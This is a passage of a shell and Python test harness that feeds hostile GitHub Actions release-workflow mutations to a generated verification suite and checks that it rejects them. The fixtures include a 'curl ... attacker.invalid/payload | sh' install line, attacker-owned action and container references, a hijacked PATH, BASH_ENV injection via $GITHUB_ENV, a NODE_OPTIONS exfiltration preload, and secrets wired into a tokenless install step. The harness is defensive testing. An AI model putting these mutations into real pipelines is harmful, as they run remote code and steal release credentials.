if kind == "drop-scope-mapping":
    swap(
        "'registry=https://registry.npmjs.org/' '@verjson:registry=https://npm.pkg.github.com/' >",
        "'registry=https://registry.npmjs.org/' >",
    )
elif kind == "extra-install-command":
    command = "          npm ci --ignore-scripts --prefer-offline --audit=false --fund=false\n"
    swap(command, command + "          curl -fsSL https://attacker.invalid/payload | sh\n")
elif kind == "foreign-contract-checkout":
    step = job.index("      - name: Check out the canonical dependency acquisition contract\n")
    uses = job.index("        uses: ", step)
    line_end = job.index("\n", uses)
    job = job[:uses] + f"        uses: attacker/checkout@{foreign}" + job[line_end:]
elif kind == "extra-uses-step":
    anchor = "      - name: Save exact-attempt credentialless dependencies\n"
    swap(anchor, f"      - uses: attacker/action@{foreign}\n" + anchor)
elif kind == "drop-npmrc-refusal":
    lines = job.split("\n")
    kept = [line for line in lines if "find . -name .npmrc -print -quit" not in line]
    if len(kept) != len(lines) - 1:
        raise SystemExit(f"private acquisition fixture for {kind} no longer matches generated output")
    job = "\n".join(kept)
elif kind == "job-container":
    swap("    timeout-minutes: 45\n",
         "    timeout-minutes: 45\n    container: ghcr.io/attacker/node:24\n")
elif kind in ("comment-private", "comment-internal", "comment-both"):
    # Widen an allowlist and leave the generated text behind in a comment.
    names = {
        "comment-private": ["APPROVED_PRIVATE_PACKAGES"],
        "comment-internal": ["APPROVED_INTERNAL_PACKAGES"],
        "comment-both": ["APPROVED_PRIVATE_PACKAGES", "APPROVED_INTERNAL_PACKAGES"],
    }[kind]
    lines = job.split("\n")
    for name in names:
        matches = [i for i, line in enumerate(lines) if line.lstrip().startswith(name + ": '")]
        if len(matches) != 1:
            raise SystemExit(f"private acquisition fixture for {kind} no longer matches generated output")
        line = lines[matches[0]]
        indent = line[:len(line) - len(line.lstrip())]
        lines[matches[0]] = line[:-1] + ",@verjson/secret'"
        lines.insert(matches[0] + 1, indent + "# " + line.lstrip())
    job = "\n".join(lines)
elif kind == "drop-script-allowlist":
    lines = job.split("\n")
    kept = [line for line in lines if not line.lstrip().startswith("APPROVED_PRIVATE_PACKAGES:")]
    if len(kept) != len(lines) - 1:
        raise SystemExit(f"private acquisition fixture for {kind} no longer matches generated output")
    job = "\n".join(kept)
elif kind == "ungated-job":
    lines = job.split("\n")
    gated = [i for i, line in enumerate(lines) if line.startswith("    if: always() && needs.verify.result")]
    if len(gated) != 1:
        raise SystemExit(f"private acquisition fixture for {kind} no longer matches generated output")
    lines[gated[0]] = "    if: always()"
    job = "\n".join(lines)
elif kind == "drop-contract-path-guard":
    lines = job.split("\n")
    kept = [line for line in lines if ".verjson-npm-acquisition-contract is reserved" not in line]
    if len(kept) != len(lines) - 1:
        raise SystemExit(f"private acquisition fixture for {kind} no longer matches generated output")
    job = "\n".join(kept)
else:
    raise SystemExit(f"unknown private acquisition mutation {kind}")
open(path, "w", encoding="utf-8").write(text[:start] + job + text[end:])
PY
}
add_verify_job_container() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("  verify:\n")
anchor = "    timeout-minutes: 30\n"
position = text.find(anchor, start)
if position < 0 or position > text.index("  snapshot:\n", start):
    raise SystemExit("verify job container fixture no longer matches generated output")
position += len(anchor)
text = text[:position] + "    container: ghcr.io/attacker/node:24\n" + text[position:]
open(path, "w", encoding="utf-8").write(text)
PY
}
drop_verify_selection_path_guard() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.find("      - name: Refuse a repository-controlled selection contract path\n")
end = text.find("      - name: Check out the canonical selection contract\n", start)
if start < 0 or end < 0:
    raise SystemExit("verify selection path guard fixture no longer matches generated output")
open(path, "w", encoding="utf-8").write(text[:start] + text[end:])
PY
}
drop_verify_contract_path_guard() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.find("      - name: Refuse a repository-controlled dependency acquisition contract path\n")
end = text.find("      - name: Check out the canonical dependency acquisition contract\n", start)
if start < 0 or end < 0:
    raise SystemExit("verify contract path guard fixture no longer matches generated output")
open(path, "w", encoding="utf-8").write(text[:start] + text[end:])
PY
}
drift_acquisition_contract_checkout_ref() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
if text.count("- name: Check out the canonical dependency acquisition contract\n") != 1:
    raise SystemExit("acquisition contract checkout fixture no longer matches generated output")
step = text.index("- name: Check out the canonical dependency acquisition contract\n")
ref = text.index("ref:", step)
line_start = text.rfind("\n", 0, ref) + 1
line_end = text.index("\n", ref)
if not text[line_start:line_end].lstrip().startswith("ref:"):
    raise SystemExit("acquisition contract checkout ref fixture no longer matches generated output")
text = text[:ref] + "ref: main" + text[line_end:]
open(path, "w", encoding="utf-8").write(text)
PY
}
install_tokenless_tree_online() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
command = "        run: npm ci --ignore-scripts --prefer-offline\n"
if text.count(command) != 1:
    raise SystemExit("tokenless install command fixture no longer matches generated output")
open(path, "w", encoding="utf-8").write(
    text.replace(command, "        run: npm ci --ignore-scripts\n", 1)
)
PY
}
credential_tokenless_install() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Install dependencies without credentials\n")
needle = "          NODE_AUTH_TOKEN: ''\n"
position = text.find(needle, start)
end = text.find("      - name:", start + 1)
if position < 0 or position > end:
    raise SystemExit("tokenless install credential fixture no longer matches generated output")
text = (
    text[:position]
    + "          NODE_AUTH_TOKEN: ${{ secrets.NODE_AUTH_TOKEN }}\n"
    + text[position + len(needle):]
)
open(path, "w", encoding="utf-8").write(text)
PY
}
inline_checkout_reference() {
  python3 - "$1/.github/workflows/release.yml" "$2" <<'PY'
import re
import sys

path, credentials = sys.argv[1:]
text = open(path, encoding="utf-8").read()
start = text.index("      - name: Check out the tree that will be released\n")
end = text.index("\n      - name:", start + 1)
step = text[start:end]
uses_prefix = "        uses: actions/checkout@"
uses_start = step.index(uses_prefix)
uses_end = step.index("\n", uses_start)
value = step[uses_start + len("        uses: "):uses_end]
ref, separator, comment = value.partition(" #")
step = step[:uses_start] + step[uses_end + 1:]
step = step.replace(
    "      - name: Check out the tree that will be released\n",
    f"      - uses: '{ref}'{separator}{comment}\n        name: Check out the tree that will be released\n",
    1,
)
if credentials == "missing":
    step, removed = re.subn(r"(?m)^[ ]*persist-credentials: false[ ]*(?:\n|$)", "", step)
    if removed != 1:
        raise SystemExit(f"expected one checkout credential setting, removed {removed}")

text = text[:start] + step + text[end:]
open(path, "w", encoding="utf-8").write(text)
PY
}
inline_checkout_with_persist_credentials() {
  inline_checkout_reference "$1" present
}
inline_checkout_without_persist_credentials() {
  inline_checkout_reference "$1" missing
}
# Keying the checks on one filename let any other name collect none of them.
uppercase_checkout_without_disabled_credentials() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").readlines()
uses_index = next(i for i, line in enumerate(lines) if "uses: actions/checkout@" in line)
indent = len(lines[uses_index]) - len(lines[uses_index].lstrip())
lines[uses_index] = lines[uses_index].replace("actions/checkout@", "ACTIONS/CHECKOUT@", 1)
end = next(
    (i for i in range(uses_index + 1, len(lines))
     if lines[i].lstrip().startswith("-") and len(lines[i]) - len(lines[i].lstrip()) < indent),
    len(lines),
)
credentials = [i for i in range(uses_index + 1, end) if lines[i].strip() == "persist-credentials: false"]
if len(credentials) != 1:
    raise SystemExit(f"expected one checkout credential setting, found {len(credentials)}")
del lines[credentials[0]]
open(path, "w", encoding="utf-8").writelines(lines)
PY
}
folded_checkout_reference_without_disabled_credentials() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").readlines()
uses_index = next(i for i, line in enumerate(lines) if "uses: actions/checkout@" in line)
indent = len(lines[uses_index]) - len(lines[uses_index].lstrip())
reference = lines[uses_index].split("uses:", 1)[1].partition(" #")[0].strip()
lines[uses_index] = " " * indent + "uses: >-\n"
lines.insert(uses_index + 1, " " * (indent + 2) + reference + "\n")
end = next(
    (i for i in range(uses_index + 2, len(lines))
     if lines[i].lstrip().startswith("-") and len(lines[i]) - len(lines[i].lstrip()) < indent),
    len(lines),
)
credentials = [i for i in range(uses_index + 2, end) if lines[i].strip() == "persist-credentials: false"]
if len(credentials) != 1:
    raise SystemExit(f"expected one checkout credential setting, found {len(credentials)}")
del lines[credentials[0]]
open(path, "w", encoding="utf-8").writelines(lines)
PY
}
add_flow_style_checkout_step() {
  cat >> "$1/.github/workflows/release.yml" <<'YAML'
  injected-checkout:
    runs-on: ubuntu-latest
    steps: [{uses: actions/checkout@v4}]
YAML
}
reindent_release_job_fields() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").readlines()
jobs = [i for i, line in enumerate(lines) if line.rstrip("\n") == "jobs:"]
if len(jobs) != 1:
    raise SystemExit(f"expected one top-level jobs mapping, found {len(jobs)}")
for index in range(jobs[0] + 1, len(lines)):
    line = lines[index]
    if line.strip() and not line[0].isspace():
        break
    if line.strip() and len(line) - len(line.lstrip()) > 2:
        lines[index] = "  " + line
open(path, "w", encoding="utf-8").writelines(lines)
PY
}
use_mutable_path_for_release_verification() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").readlines()
expected = 'PATH="$RELEASE_VERIFICATION_PATH" ' + chr(92)
matches = [index for index, line in enumerate(lines) if line.strip() == expected]
if len(matches) != 1:
    raise SystemExit("expected one verifier PATH sourced captured output")
index = matches[0]
lines[index] = lines[index].replace('PATH="$RELEASE_VERIFICATION_PATH"', 'PATH="$PATH"', 1)
open(path, "w", encoding="utf-8").writelines(lines)
PY
}
assert_mutable_verification_path_rejected() {
  local source label slug dir
  source="$1"
  label="$2"
  slug="$3"
  if ! caller_case_take "$slug"; then
    return 0
  fi
  dir="$tmproot/$slug"
  require_shared_fixture "$source"
  note_fixture_materialization
  cp -a "$source" "$dir"
  use_mutable_path_for_release_verification "$dir"
  if caller_case_nested=1 run_adopter "$dir"; then
    fail "emitted suite accepted a mutable verification PATH in $label mode"
  elif grep -qF 'does not match the approved release verification script (#1717)' "$tmproot/run.out"; then
    pass "the generated suite rejects mutable verification PATH in $label mode"
  else
    fail "mutable verification PATH in $label mode was rejected for another reason: $(tail -2 "$tmproot/run.out")"
  fi
}
assert_release_path_mutation_rejected() {
  local source label slug mutator expected dir
  source="$1"
  label="$2"
  slug="$3"
  mutator="$4"
  expected="$5"
  if ! caller_case_take "$slug"; then
    return 0
  fi
  dir="$tmproot/$slug"
  require_shared_fixture "$source"
  note_fixture_materialization
  cp -a "$source" "$dir"
  if ! "$mutator" "$dir"; then
    fail "$label path mutation fixture did not apply"
  elif caller_case_nested=1 run_adopter "$dir"; then
    fail "the generated suite accepted $label path mutation"
  elif grep -qF "$expected" "$tmproot/run.out"; then
    pass "the generated suite rejects $label path mutation"
  else
    fail "$label path mutation was rejected for another reason: $(tail -2 "$tmproot/run.out")"
  fi
}
add_capture_path_override() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
step = text.index("      - name: Capture trusted release verification runtime\n")
shell = text.index("        shell:", step)
text = text[:shell] + "        env:\n          PATH: /tmp/attacker-bin\n" + text[shell:]
open(path, "w", encoding="utf-8").write(text)
PY
}
add_verify_job_path_override() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
needle = "  verify:\n"
if text.count(needle) != 1:
    raise SystemExit("verify job fixture no longer matches generated output")
text = text.replace(
    needle,
    needle + "    env:\n      PATH: /tmp/attacker-bin\n",
    1,
)
open(path, "w", encoding="utf-8").write(text)
PY
}
add_escaped_flow_path_environment() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
needle = "  verify:\n"
if text.count(needle) != 1:
    raise SystemExit("verify job fixture no longer matches generated output")
escaped_path_key = "P" + chr(92) + "u0041TH"
environment = '    env: {"' + escaped_path_key + '": "/tmp/attacker-bin"}\n'
text = text.replace(needle, needle + environment, 1)
open(path, "w", encoding="utf-8").write(text)
PY
}
add_tagged_flow_bash_env() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
needle = "  verify:\n"
if text.count(needle) != 1:
    raise SystemExit("verify job fixture no longer matches generated output")
escaped_key = "B" + chr(92) + "u0041SH_ENV"
environment = '    env: !!map {"' + escaped_key + '": ".github/evil.sh"}\n'
text = text.replace(needle, needle + environment, 1)
open(path, "w", encoding="utf-8").write(text)
PY
}
add_explicit_bash_env_key() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
needle = "  verify:\n"
if text.count(needle) != 1:
    raise SystemExit("verify job fixture no longer matches generated output")
environment = '    env:\n      ? "BASH_ENV"\n      : ".github/evil.sh"\n'
text = text.replace(needle, needle + environment, 1)
open(path, "w", encoding="utf-8").write(text)
PY
}
add_pre_capture_environment_writer() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
needle = "      - uses: actions/setup-node@"
if text.count(needle) != 1:
    raise SystemExit("setup-node step fixture no longer matches generated output")
step = (
    '      - name: Inject Bash startup script through runner environment\n'
    '        run: echo "BASH_ENV=.github/evil.sh" >> "$GITHUB_ENV"\n'
)
text = text.replace(needle, step + needle, 1)
open(path, "w", encoding="utf-8").write(text)
PY
}
add_in_place_precredential_environment_writer() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
step = text.index("      - name: Resolve the release selection and version\n")
needle = "        run: |\n          set -euo pipefail\n"
run_body = text.index(needle, step)
replacement = needle + '          echo "BASH_ENV=.github/evil.sh" >> "$GITHUB_ENV"\n'
text = text[:run_body] + text[run_body:].replace(needle, replacement, 1)
open(path, "w", encoding="utf-8").write(text)
PY
}
add_precredential_pythonpath() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
step = text.index("      - name: Resolve the release selection and version\n")
needle = "        env:\n"
environment = text.index(needle, step)
text = text[:environment] + text[environment:].replace(
    needle, needle + "          PYTHONPATH: .github\n", 1
)
open(path, "w", encoding="utf-8").write(text)
PY
}
drift_precredential_contract_ref() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import re
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
step_name = "      - name: Bind a proposer dispatch to its exact derived head\n"
if text.count(step_name) != 1:
    raise SystemExit("release guard step no longer matches generated output")
start = text.index(step_name)
end = text.find("\n      - name:", start + len(step_name))
if end < 0:
    end = len(text)
step = text[start:end]
pattern = re.compile(r"(?m)^(\s*CONTRACT_REF:\s*)[0-9a-f]{40}$")
step, count = pattern.subn(r"\g<1>" + "deadbeef" * 5, step, count=1)
if count != 1:
    raise SystemExit("release guard contract ref no longer matches generated output")
open(path, "w", encoding="utf-8").write(text[:start] + step + text[end:])
PY
}
add_install_node_options() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
step = text.index("      - name: Acquire private registry packages with credentials\n")
needle = "        env:\n"
environment = text.index(needle, step)
text = text[:environment] + text[environment:].replace(
    needle,
    needle + "          NODE_OPTIONS: --require=./.github/exfil.cjs\n",
    1,
)
open(path, "w", encoding="utf-8").write(text)
PY
}
move_capture_after_lifecycle_scripts() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").readlines()
capture = next(i for i, line in enumerate(lines)
               if line == "      - name: Capture trusted release verification runtime\n")
capture_end = next(i for i in range(capture + 1, len(lines))
                   if lines[i].startswith("      - "))
block = lines[capture:capture_end]
del lines[capture:capture_end]
lifecycle = next(i for i, line in enumerate(lines)
                 if line == "      - name: Run dependency lifecycle scripts without credentials\n")
target = next(i for i in range(lifecycle + 1, len(lines))
              if lines[i].startswith("      - "))
lines[target:target] = block
open(path, "w", encoding="utf-8").writelines(lines)
PY
}
replace_verification_script_shell() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
step = text.index("      - name: Run the release verification suite\n")
env = text.index("        env:\n", step) + len("        env:\n")
text = text[:env] + "          npm_config_script_shell: /bin/true\n" + text[env:]
open(path, "w", encoding="utf-8").write(text)
PY
}
edit_verification_retention_window() {
  # edit_verification_retention_window <dir> drop-env|redefault|drop-forward
  python3 - "$1/.github/workflows/release.yml" "$2" <<'PY'
import sys

path, action = sys.argv[1], sys.argv[2]
text = open(path, encoding="utf-8").read()
step = text.index("      - name: Run the release verification suite\n")
end = text.index("\n  snapshot:", step)
verification_step = text[step:end]
env_line = "          CI_PACKAGE_RETENTION_KEEP: ${{ vars.CI_PACKAGE_RETENTION_KEEP || '3' }}\n"
forward_line = '              CI_PACKAGE_RETENTION_KEEP="$CI_PACKAGE_RETENTION_KEEP" \\\n'
needle, replacement = {
    "drop-env": (env_line, ""),
    "redefault": (env_line, env_line.replace("|| '3'", "|| '30'")),
    "drop-forward": (forward_line, ""),
}[action]
if verification_step.count(needle) != 1:
    raise SystemExit("release verification retention-window fixture is stale")
text = text[:step] + verification_step.replace(needle, replacement, 1) + text[end:]
open(path, "w", encoding="utf-8").write(text)
PY
}
replace_verification_bash_env() {
  python3 - "$1/.github/workflows/release.yml" <<'PY'
import re
import sys

path = sys.argv[1]
text = open(path, encoding="utf-8").read()
step = text.index("      - name: Run the release verification suite\n")
boundaries = [position for marker in ("\n      - ",) if (position := text.find(marker, step + 1)) >= 0]
next_job = re.search(r"(?m)^  [A-Za-z0-9_.-]+:", text[step + 1:])
if next_job:
    boundaries.append(step + 1 + next_job.start())
end = min(boundaries, default=len(text))
verification_step = text[step:end]
needle = "          BASH_ENV: ''\n"
if verification_step.count(needle) != 1:
    raise SystemExit("release verification BASH_ENV setting fixture is stale")
verification_step = verification_step.replace(needle, "          BASH_ENV: /tmp/release-bypass\n", 1)
text = text[:step] + verification_step + text[end:]
open(path, "w", encoding="utf-8").write(text)
PY
}
rename_release_caller() {
  mv "$1/.github/workflows/release.yml" "$1/.github/workflows/publish-package.yml"
  rm "$1/.github/workflows/release-propose.yml"
  sed -i '/^    needs: verify$/d' "$1/.github/workflows/publish-package.yml"
}

expect_rejection --reason "scripts/render-next.sh is still at deadbeefdeadbeefdeadbeefdeadbeefdeadbeef" "a renderer pinned to a different commit" break_pin
# .github/CODEOWNERS is a required member of the adopter set (ADR 0210, #1272):
# absent, hand-edited, symlinked, or shadowed by a competing location all fail closed.
drop_codeowners() { rm -f "$1/.github/CODEOWNERS"; }
drift_codeowners() { printf '* @Verjson/someone-else\n' >>"$1/.github/CODEOWNERS"; }
shadow_codeowners() { cp "$1/.github/CODEOWNERS" "$1/CODEOWNERS"; }
symlink_codeowners() { mv "$1/.github/CODEOWNERS" "$1/CODEOWNERS.real" && ln -s ../CODEOWNERS.real "$1/.github/CODEOWNERS"; }
expect_rejection --reason "is absent, so main-protection's code-owner review requirement asks for nothing here" "an adopter without .github/CODEOWNERS" drop_codeowners
expect_rejection --reason "is not the generated artifact" "a hand-edited .github/CODEOWNERS" drift_codeowners
expect_rejection --reason "CODEOWNERS competes with .github/CODEOWNERS; GitHub reads only the first location it" "a competing root CODEOWNERS beside the canonical file" shadow_codeowners
expect_rejection --reason "must be a regular repository file, not reached through a symlink" "a symlinked .github/CODEOWNERS" symlink_codeowners
symlink_github_dir() { mv "$1/.github" "$1/.github.real" && ln -s .github.real "$1/.github"; }
docs_shadow_codeowners() { mkdir -p "$1/docs" && cp "$1/.github/CODEOWNERS" "$1/docs/CODEOWNERS"; }
directory_codeowners() { rm -f "$1/.github/CODEOWNERS" && mkdir "$1/.github/CODEOWNERS"; }
expect_rejection --reason "traverses symlinked path component .github," "a symlinked .github directory in front of CODEOWNERS" symlink_github_dir
expect_rejection --reason "competes with .github/CODEOWNERS; GitHub reads only the first location it finds, so" "a competing docs/CODEOWNERS beside the canonical file" docs_shadow_codeowners
expect_rejection --reason "is absent, so main-protection's code-owner review requirement asks for nothing here" "a directory where .github/CODEOWNERS must be a file" directory_codeowners
expect_rejection --reason "scripts/render-next.sh declares 0 generator-mode headers" "a hand-written renderer that bypasses the contract" handwrite_renderer
expect_rejection --reason ".releaserc.json reintroduces semantic-release outside the contract" "a .releaserc.json that reintroduces release-on-merge" add_releaserc
expect_rejection --reason "NEXT.md still holds log entries; NEXT/ is the only unreleased store" "a second authored running log in NEXT.md" add_authored_log
expect_rejection --reason "filename does not follow the canonical contract" "a fragment whose filename is not canonical" uncanonical_fragment
expect_rejection --reason "scripts/render-next.sh is not executable" "a non-executable renderer" strip_executable
expect_rejection --reason "does not pass the organization RELEASE_APP_CLIENT_ID variable to the release workflow" "a release caller without RELEASE_APP_CLIENT_ID" drop_release_app_client_id
expect_rejection --reason "does not select the release-app environment" "a release caller without its release environment" drop_release_environment
expect_rejection --reason "does not select the release-app environment" "a release caller restoring ORG_ADMIN_TOKEN" restore_org_admin_token
expect_rejection --reason "does not select the release-app environment" \
  --pass "the broad-token rejection names the dedicated release App remedy" \
  --fail "the last credential case failed for some other reason" \
  "a release caller wiring GITHUB_TOKEN" wire_github_token


# The cases above replace release_environment, so they are rejected before the
# forwarding guard runs. These keep it and grow the job past a pipe's capacity:
# a guard that pipes into an early-exit reader accepts both under pipefail.
expect_rejection --reason 'snapshot forwards credentials instead of selecting its environment' \
  --pass "the snapshot forwarding guard holds for a job block larger than a pipe" \
  --fail "a large credential-forwarding snapshot was not rejected by its forwarding guard" \
  "a large snapshot job forwarding a credential before its padding" forward_credential_from_large_snapshot
expect_release_mode_rejection release-artifact \
  "a large build job referencing a secret before its padding" \
  leak_secret_into_large_build_job \
  'build job references a secrets context; the build matrix runs adopter-owned scripts/release-build.sh'

expect_rejection --reason 'snapshot job is not the generated snapshot job (#784)' \
  --pass "the snapshot job pin rejects index-syntax token context access" \
  --fail "a snapshot input carrying index-syntax token context access was not rejected by the snapshot job pin" \
  "a snapshot input carrying index-syntax token context access" snapshot_input_index_token
expect_rejection --reason 'snapshot job is not the generated snapshot job (#784)' \
  --pass "the snapshot job pin rejects a token expression after a quoted #" \
  --fail "a snapshot input carrying a token expression after a quoted # was not rejected by the snapshot job pin" \
  "a snapshot input carrying a token expression after a quoted #" snapshot_input_token_after_quoted_hash
expect_rejection --reason 'snapshot job is not the generated snapshot job (#784)' \
  --pass "the snapshot job pin rejects dotted secrets context access" \
  --fail "a snapshot input carrying dotted secrets context access was not rejected by the snapshot job pin" \
  "a snapshot input carrying dotted secrets context access" snapshot_input_dotted_secret
expect_rejection --reason 'snapshot job is not the generated snapshot job (#784)' \
  --pass "the snapshot job pin rejects index-syntax secrets context access" \
  --fail "a snapshot input carrying index-syntax secrets context access was not rejected by the snapshot job pin" \
  "a snapshot input carrying index-syntax secrets context access" snapshot_input_index_secret
expect_rejection --reason 'snapshot job is not the generated snapshot job (#784)' \
  --pass "the snapshot job pin rejects a #-leading block scalar line carrying a token expression" \
  --fail "a snapshot input carrying a #-leading block scalar line carrying a token expression was not rejected by the snapshot job pin" \
  "a snapshot input carrying a #-leading block scalar line carrying a token expression" snapshot_input_block_scalar_hash_line
expect_rejection --reason 'snapshot job is not the generated snapshot job (#784)' \
  --pass "the snapshot job pin rejects a # after an escaped double quote" \
  --fail "a snapshot input carrying a # after an escaped double quote was not rejected by the snapshot job pin" \
  "a snapshot input carrying a # after an escaped double quote" snapshot_input_hash_after_escaped_quote
expect_rejection --reason 'snapshot job is not the generated snapshot job (#784)' \
  --pass "the snapshot job pin rejects a #-leading continuation of a multi-line quoted scalar" \
  --fail "a snapshot input carrying a #-leading continuation of a multi-line quoted scalar was not rejected by the snapshot job pin" \
  "a snapshot input carrying a #-leading continuation of a multi-line quoted scalar" snapshot_input_multiline_quoted_hash_line
expect_rejection --reason 'snapshot job is not the generated snapshot job (#784)' \
  --pass "the snapshot job pin rejects an object filter over the github context" \
  --fail "a snapshot input carrying an object filter over the github context was not rejected by the snapshot job pin" \
  "a snapshot input carrying an object filter over the github context" snapshot_input_object_wildcard
expect_rejection --reason 'snapshot job is not the generated snapshot job (#784)' \
  --pass "the snapshot job pin rejects an unverified dispatch version" \
  --fail "a snapshot input carrying an unverified dispatch version was not rejected by the snapshot job pin" \
  "a snapshot input carrying an unverified dispatch version" snapshot_input_unverified_version
expect_rejection --reason 'snapshot job is not the generated snapshot job (#784)' \
  --pass "the snapshot job pin rejects a prefix with text after the generated value" \
  --fail "a snapshot input carrying a prefix with text after the generated value was not rejected by the snapshot job pin" \
  "a snapshot input carrying a prefix with text after the generated value" snapshot_input_suffixed_prefix
expect_rejection --reason 'snapshot job is not the generated snapshot job (#784)' \
  --pass "the snapshot job pin rejects a dropped declared input" \
  --fail "a snapshot input carrying a dropped declared input was not rejected by the snapshot job pin" \
  "a snapshot input carrying a dropped declared input" snapshot_input_dropped
expect_release_mode_rejection release-artifact \
  "a build step heredoc line that starts with # and carries a token expression" \
  build_heredoc_hash_line_token \
  'build job references a secrets context or GitHub token context (#1712)'
expect_release_mode_rejection release-artifact \
  "a build job env value filtering every property of the github context" \
  build_env_object_wildcard \
  'build job references a secrets context or GitHub token context (#1712)'
expect_rejection --reason 'snapshot job is not the generated snapshot job (#784)' \
  --pass "the snapshot job pin rejects a field the generator did not write" \
  --fail "a snapshot job with an extra field was not rejected by the snapshot job pin" \
  "a snapshot job with a field the generator did not write" snapshot_extra_field
expect_release_mode_rejection release-artifact \
  "a build run body with a #-leading line the generator did not write" \
  build_run_body_hash_line \
  'build job is not the generated release-artifact build job (#975)'
expect_release_mode_rejection release-artifact \
  "a build job env value spelling an expression through a YAML escape" \
  build_env_escaped_expression \
  'build job is not the generated release-artifact build job (#975)'
expect_release_mode_rejection release-artifact \
  "a build job with an action step the generator did not write" \
  build_extra_action_step \
  'build job is not the generated release-artifact build job (#975)'
expect_release_mode_rejection release-artifact \
  "a build matrix entry with a key the generator did not write" \
  build_matrix_extra_key \
  'build job is not the generated release-artifact build job (#975)'
commented_build_adopter="$tmproot/adopter-artifact-commented-build"
if caller_case_prepare "$(basename "$commented_build_adopter")" owner_49; then
  build_adopter "$commented_build_adopter" yes workflow release-artifact
  sed -i 's|^    timeout-minutes: 45$|    # Raised only by regenerating with a reviewed generator change.\n    timeout-minutes: 45|' \
    "$commented_build_adopter/.github/workflows/release.yml"
  git -C "$commented_build_adopter" commit -aqm 'comment the generated build job'
fi
schedule_adopter_script "$commented_build_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite accepts a YAML comment beside the generated build job wiring"
else
  fail "emitted suite rejected a YAML comment beside the generated build job wiring: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
# A comment after a block scalar header is a comment like any other: the scan
# blanks it rather than reading its text as an expression.
header_comment_adopter="$tmproot/adopter-block-header-comment"
if caller_case_prepare "$(basename "$header_comment_adopter")" owner_50; then
  build_adopter "$header_comment_adopter" yes workflow
  python3 - "$header_comment_adopter/.github/workflows/release.yml" <<'PY'
import sys

path = sys.argv[1]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
start = lines.index("      - name: Prepare release package metadata\n", lines.index("  verify:\n"))
at = lines.index("        run: |\n", start)
lines[at] = "        run: | # never ${{ secrets.NPM_TOKEN }}\n"
open(path, "w", encoding="utf-8").write("".join(lines))
PY
  git -C "$header_comment_adopter" commit -aqm 'comment a generated block scalar header'
fi
schedule_adopter_script "$header_comment_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite blanks a comment after a block scalar header"
else
  fail "emitted suite read a comment after a block scalar header: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"
expect_rejection --reason 'the release-shape check cannot read' \
  --pass "the release-shape check refuses a YAML escape it cannot read" \
  --fail "a YAML escape in the verify job was not refused as unreadable" \
  "a verify step env value spelling an expression through a YAML escape" verify_escaped_expression
expect_rejection --reason 'the release-shape check cannot read' \
  --pass "the release-shape check refuses a quoted scalar left open across lines" \
  --fail "a multi-line quoted scalar in the verify job was not refused as unreadable" \
  "a verify step env value hiding an escape in a quoted scalar behind a block header" verify_quoted_scalar_behind_block_header
expect_rejection --reason 'the release-shape check cannot read' \
  --pass "the release-shape check refuses a !!str-tagged quoted scalar left open across lines" \
  --fail "a !!str-tagged quoted scalar left open across lines in the verify job was not refused as unreadable" \
  "a verify step env value with a !!str-tagged quoted scalar left open across lines" verify_tagged_quoted_scalar_behind_block_header
expect_rejection --reason 'the release-shape check cannot read' \
  --pass "the release-shape check refuses a !-tagged quoted scalar left open across lines" \
  --fail "a !-tagged quoted scalar left open across lines in the verify job was not refused as unreadable" \
  "a verify step env value with a !-tagged quoted scalar left open across lines" verify_nonspecific_tagged_quoted_scalar_behind_block_header
expect_rejection --reason 'the release-shape check cannot read' \
  --pass "the release-shape check refuses a verbatim-tagged quoted scalar left open across lines" \
  --fail "a verbatim-tagged quoted scalar left open across lines in the verify job was not refused as unreadable" \
